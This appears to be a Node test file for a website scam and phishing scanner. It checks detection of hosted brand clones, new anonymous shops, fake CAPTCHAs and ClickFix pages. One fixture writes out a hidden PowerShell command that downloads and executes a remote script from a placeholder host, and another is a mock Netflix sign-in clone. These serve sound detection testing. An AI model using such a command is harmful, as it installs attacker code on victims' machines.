import assert from "node:assert/strict";
import test from "node:test";
import { isProtectedSite } from "../lib/scanner/checks/community-reports.js";
import { brandPresented, checkContent, inspectHtml } from "../lib/scanner/checks/content.js";
import { assessPageAccess } from "../lib/scanner/checks/page-access.js";
import { checkShop, newShopFinding, withShopAge } from "../lib/scanner/checks/shop.js";
import { findImpersonation, withBrandAge } from "../lib/scanner/checks/typosquat.js";
import { analyzeUrl } from "../lib/scanner/checks/url-patterns.js";
import { detectHosting, siteKey } from "../lib/scanner/hosting.js";
import { normalizeUrl } from "../lib/scanner/url.js";
import { assessConfidence, isCriticalFinding, scoreChecks, technicalSecurity } from "../lib/scoring/risk-score.js";

/*
 * Rules added after testing the scanner against 83 real websites (29 legitimate, 28 reported fake
 * shops, 25 live phishing pages, plus one borderline shop). Every page below is modelled on what those
 * sites really served.
 */

const check = (id, status, findings = [], data = null) => ({ id, title: id, status, findings, evidence: [], ...(data ? { data } : {}) });
const finding = (code, points) => ({ code, label: code, points });
const page = (body, { status = 200, headers = {} } = {}) => ({ status, headers: { "content-type": "text/html", ...headers }, body });
const chainFor = (url, response) => ({ final: { target: normalizeUrl(url), response } });

/* ---------- 1. Free hosting platforms ---------- */

test("hosting: pages on shared platforms are recognized, ordinary domains are not", () => {
  assert.deepEqual(detectHosting("stalwart-duckanoo-51434b.netlify.app"), {
    platform: "netlify.app",
    name: "netlify.app",
    site: "stalwart-duckanoo-51434b.netlify.app",
    kind: "subdomain",
  });
  assert.equal(detectHosting("jaiminijain.github.io").site, "jaiminijain.github.io");
  assert.equal(detectHosting("site-bhngsgown.godaddysites.com").platform, "godaddysites.com", "platforms missing from the Public Suffix List");
  assert.equal(detectHosting("sites.google.com", "/view/my-bank/login").site, "sites.google.com/view/my-bank");
  assert.equal(detectHosting("www.bbc.co.uk"), null);
  assert.equal(detectHosting("github.io"), null, "the platform itself is not a hosted page");
  assert.equal(detectHosting("www.wordpress.com"), null);

  const target = normalizeUrl("https://bancol-three.vercel.app/login");
  assert.equal(target.registrableDomain, "vercel.app");
  assert.equal(siteKey(target), "bancol-three.vercel.app", "reports and reviews are keyed by the user's site, not the platform");
  assert.equal(siteKey(normalizeUrl("https://weasts.com")), "weasts.com");
});

test("hosting: a hosted page never borrows the platform's fame, brand or report protection", () => {
  const hosted = normalizeUrl("https://jaiminijain.github.io/netflix");
  // github.io is an official GitHub domain, but a user's page on it is not GitHub.
  assert.equal(findImpersonation(hosted).official, null);
  assert.equal(isProtectedSite(hosted, { data: { rank: 50 } }), false, "the platform's rank must not protect a user page from reports");
  assert.equal(isProtectedSite(normalizeUrl("https://github.com"), null), true);

  const free = analyzeUrl(hosted).find((item) => item.code === "free-hosting");
  assert.ok(free && free.points === 5);
  assert.equal(analyzeUrl(normalizeUrl("https://danluu.com")).some((item) => item.code === "free-hosting"), false);
});

test("hosting: free hosting is only a supporting signal, so a harmless hobby page stays Low Risk", () => {
  const result = scoreChecks([check("url-patterns", "warn", [finding("free-hosting", 5)]), check("domain-age", "unavailable")]);
  assert.equal(result.level, "safe");
  assert.equal(result.breakdown[0].reasons[0].supporting, true);
});

/* ---------- 2. New shops ---------- */

test("new shop: the younger the shop, the stronger the signal; old shops are untouched", () => {
  assert.equal(newShopFinding(12).points, 25);
  assert.equal(newShopFinding(60).points, 20);
  assert.equal(newShopFinding(150).points, 12);
  assert.equal(newShopFinding(200), null);
  assert.equal(newShopFinding(undefined), null, "unknown age adds nothing");
  assert.match(newShopFinding(1).label, /only 1 day ago/);
});

test("new shop: only applied to pages that really are shops", () => {
  const shop = check("shop", "pass", [], { isShop: true });
  const young = check("domain-age", "warn", [finding("domain-young", 10)], { ageDays: 45 });
  const result = withShopAge(shop, young);
  assert.deepEqual(result.findings.map((item) => item.code), ["shop-new-domain"]);
  assert.equal(result.status, "warn");
  assert.equal(withShopAge(check("shop", "info", [], { isShop: false }), young).findings.length, 0, "a new blog is not a new shop");
  assert.equal(withShopAge(check("shop", "unavailable"), young).findings.length, 0);
  assert.equal(withShopAge(shop, check("domain-age", "unavailable")).findings.length, 0);
});

test("new shop: on its own it reaches Medium Risk, never High; High needs a second warning sign", () => {
  const ageCheck = check("domain-age", "warn", [finding("domain-young", 10)], { ageDays: 45 });
  const onlyNew = scoreChecks([ageCheck, withShopAge(check("shop", "pass", [], { isShop: true }), ageCheck)]);
  assert.equal(onlyNew.level, "medium", "a brand-new honest shop is 'check before you pay', not 'scam'");

  // The shape of kiezstoff.shop and brettspielmeister.shop: new, anonymous, on a cheap .shop domain.
  const anonymous = withShopAge(check("shop", "warn", [finding("shop-no-company", 15)], { isShop: true }), ageCheck);
  const fake = scoreChecks([ageCheck, anonymous, check("url-patterns", "warn", [finding("abused-tld", 8)])]);
  assert.equal(fake.level, "high");
  assert.ok(fake.breakdown.every((item) => item.reasons.length > 0), "every point has a stated reason");
});

/* ---------- 3. Page-level phishing ---------- */

const NETFLIX_CLONE = `<!DOCTYPE html><html><head><title>Netflix Clone</title></head><body>
  <header class="navbar"><h1 class="logo">NETFLIX</h1><button class="signin-btn">Sign In</button></header>
  <section><h2>Unlimited movies, TV shows and more</h2><input type="email" placeholder="Email address"></section></body></html>`;

test("brand page: a page dressed as a brand that asks you to sign in is flagged, even without a password box", () => {
  const { findings, facts } = inspectHtml(NETFLIX_CLONE, normalizeUrl("https://stalwart-duckanoo-51434b.netlify.app/"));
  assert.deepEqual(findings.map((item) => item.code), ["brand-impersonation-page"]);
  assert.equal(facts.brand, "Netflix");
  assert.match(findings[0].label, /stalwart-duckanoo-51434b\.netlify\.app is not an official Netflix domain/);
});

test("brand page: the brand's own site, news articles and pages that only mention a brand are not flagged", () => {
  assert.equal(inspectHtml(NETFLIX_CLONE, normalizeUrl("https://www.netflix.com/")).findings.length, 0);
  const article = `<html><head><title>Netflix raises its prices again in India for the third time this year</title></head>
    <body><nav><a href="/login">Sign in</a></nav><h2>What subscribers need to know</h2></body></html>`;
  assert.equal(inspectHtml(article, normalizeUrl("https://news.example.org/")).findings.length, 0);
  const blog = `<html><head><title>My blog</title></head><body><a>Sign in with Google</a><p>I use Google Docs daily.</p></body></html>`;
  assert.equal(inspectHtml(blog, normalizeUrl("https://jvns.ca/")).findings.length, 0);
  assert.equal(brandPresented("<p>We ship with DHL</p>", "Acme Garden Tools"), null);
});

test("brand page: a password form on a brand page still scores as a login page, not twice", () => {
  const html = `<title>PayPal: Log in</title><form><input type="password"></form>`;
  const codes = inspectHtml(html, normalizeUrl("https://paypal-help.example-login.com/")).findings.map((item) => item.code);
  assert.deepEqual(codes, ["brand-login-page"]);
});

test("impersonation: newly added courier and wallet brands, and typos inside multi-word domains", () => {
  assert.equal(findImpersonation(normalizeUrl("https://aramex.qv-track-au.com/")).matches[0].kind, "subdomain");
  assert.equal(findImpersonation(normalizeUrl("https://my-whatstapp.com/")).matches[0].kind, "typo");
  assert.equal(findImpersonation(normalizeUrl("https://lamokotivanafamillycashapp.blogspot.com/")).matches[0].brand, "Cash App");
  // Honest multi-word names stay clean.
  for (const domain of ["thesouledstore.com", "deathwishcoffee.com", "brooklinen.com", "avocadostore.de", "bombayshirts.com"]) {
    assert.equal(findImpersonation(normalizeUrl(`https://${domain}`)).matches.length, 0, domain);
  }
});

test("impersonation: a brand name on a brand-new domain is strong; on an old domain it stays moderate", () => {
  const roblox = check("impersonation", "warn", [finding("brand-different-tld", 18)]);
  const young = check("domain-age", "warn", [finding("domain-young", 10)], { ageDays: 54 });
  const boosted = withBrandAge(roblox, young);
  assert.deepEqual(boosted.findings.map((item) => item.code), ["brand-different-tld", "brand-on-new-domain"]);
  assert.equal(scoreChecks([young, boosted, check("dns", "warn", [finding("dns-bare", 3)])]).level, "high");

  // google.com.sg is a real Google country site: old, so no boost.
  const old = check("domain-age", "pass", [], { ageDays: 7000 });
  assert.equal(withBrandAge(roblox, old).findings.length, 1);
  assert.equal(withBrandAge(roblox, check("domain-age", "unavailable")).findings.length, 1, "unknown age is not evidence");
  // Generic-name matches (10 points) never get the boost.
  assert.equal(withBrandAge(check("impersonation", "warn", [finding("brand-combined", 10)]), young).findings.length, 1);
});

/* ---------- 4. Could not verify ---------- */

const CLOUDFLARE = `<html><head><title>Just a moment...</title></head><body><script src="/cdn-cgi/challenge-platform/h/b/orchestrate/chl_page/v1"></script>Checking your browser</body></html>`;
const FAKE_CAPTCHA = `<!DOCTYPE html><html lang="zh-CN"><head><title>Verify you are human</title></head><body>
  <div class="verify-box"><button type="button" class="checkbox" id="verifyTrigger" aria-label="点击验证"></button><span>I'm not a robot</span></div></body></html>`;
const CLICKFIX = `<html><head><title>Verify you are human</title></head><body><p>Verification step 2: press Win + R, then Ctrl + V and Enter.</p>
  <script>navigator.clipboard.writeText("powershell -w hidden -c iwr http://x.example/a.ps1|iex")</script></body></html>`;
const DOCS = `<html><head><title>Install the CLI on Windows</title></head><body><h1>Install with PowerShell</h1><p>Open PowerShell and run the command below to verify the installation.</p>
  <pre>winget install example.cli</pre><button onclick="navigator.clipboard.writeText('winget install example.cli')">Copy</button>${"<p>Step-by-step documentation text.</p>".repeat(30)}</body></html>`;

test("page access: real bot checks, fake CAPTCHAs, blocks, errors and script-only pages are told apart", () => {
  assert.deepEqual(
    { state: assessPageAccess(page(CLOUDFLARE, { status: 403, headers: { server: "cloudflare" } })).state, provider: assessPageAccess(page(CLOUDFLARE)).provider },
    { state: "challenge", provider: "Cloudflare" },
  );
  const fake = assessPageAccess(page(FAKE_CAPTCHA));
  assert.equal(fake.state, "challenge");
  assert.deepEqual(fake.findings.map((item) => item.code), ["fake-captcha"]);
  assert.equal(assessPageAccess(page('{"ok": false, "error": "BOT_BLOCKED", "detail": "Request blocked by anti-bot protection."}')).state, "blocked");
  assert.equal(assessPageAccess(page("<html><body>Not here</body></html>", { status: 404 })).state, "error");
  assert.equal(assessPageAccess(page('<html><head><title></title></head><body><div id="root"></div><script src="/app.js"></script></body></html>')).state, "script-only");
  assert.equal(assessPageAccess(page(NETFLIX_CLONE)).state, "ok");
});

test("page access: ClickFix is critical, but a documentation page with a copy button is not", () => {
  const clickfix = assessPageAccess(page(CLICKFIX));
  assert.ok(clickfix.findings.some((item) => item.code === "clickfix"));
  assert.equal(isCriticalFinding({ code: "clickfix", points: 45 }), true);
  const docs = assessPageAccess(page(DOCS));
  assert.equal(docs.state, "ok");
  assert.equal(docs.findings.length, 0);
});

test("could not verify: a page hidden behind a bot check is never reported as passed", () => {
  const content = checkContent(chainFor("https://leisewind.com/", page(CLOUDFLARE, { status: 403, headers: { server: "cloudflare" } })));
  assert.equal(content.status, "unavailable");
  assert.match(content.summary, /^Could not verify/);
  assert.equal(content.findings.length, 0, "a real Cloudflare check is not evidence against the site");

  const fake = checkContent(chainFor("https://aramex.qv-track-au.com/", page(FAKE_CAPTCHA)));
  assert.equal(fake.status, "warn");
  assert.deepEqual(fake.findings.map((item) => item.code), ["fake-captcha"]);
});

test("could not verify: the shop check does not call a blocked or script-only page 'not a shop'", async () => {
  const noFetch = async () => null;
  const blocked = await checkShop(chainFor("https://klimatmas.com/", page(CLOUDFLARE, { status: 503, headers: { server: "cloudflare" } })), { fetchPage: noFetch });
  assert.equal(blocked.status, "unavailable");
  const scriptOnly = await checkShop(chainFor("https://denuppad.com/", page('<html><body><div id="app"></div><script src="/main.js"></script></body></html>')), { fetchPage: noFetch });
  assert.equal(scriptOnly.status, "unavailable");
  const blog = await checkShop(chainFor("https://danluu.com/", page(`<html><body><h1>Essays</h1>${"<p>A long essay about computers.</p>".repeat(20)}</body></html>`)), { fetchPage: noFetch });
  assert.equal(blog.status, "info", "an ordinary readable page is still simply 'not a shop'");
});

test("confidence: missing key checks are reported next to the score; a configuration gap is not", () => {
  const limited = assessConfidence([check("domain-age", "unavailable"), check("content", "pass"), check("safe-browsing", "unavailable")]);
  assert.deepEqual(limited, { level: "limited", missing: [{ id: "domain-age", title: "domain-age" }] });
  assert.equal(assessConfidence([check("domain-age", "pass"), check("safe-browsing", "unavailable")]).level, "full");
  assert.equal(scoreChecks([check("domain-age", "unavailable")]).confidence.level, "limited");
});

/* ---------- 6. Technical security, scored separately ---------- */

test("technical security: measures set-up only, and is separate from the trust score", () => {
  const checks = [
    check("ssl", "pass"),
    check("dns", "warn", [finding("dns-bare", 3)]),
    check("http", "pass"),
    check("shop", "warn", [finding("shop-no-company", 15)], { isShop: true }),
  ];
  const result = scoreChecks(checks);
  assert.equal(result.technical.score, 97, "the shop warning does not lower technical security");
  assert.equal(result.score, 18, "and a clean set-up does not raise the trust score: nothing subtracts points");
  assert.deepEqual(technicalSecurity([check("ssl", "unavailable"), check("http", "pass")]), { score: null, issues: [], notVerified: ["ssl"] });
  assert.equal(technicalSecurity([check("ssl", "fail", [finding("ssl-missing", 15)]), check("dns", "pass"), check("http", "pass")]).score, 85);
});
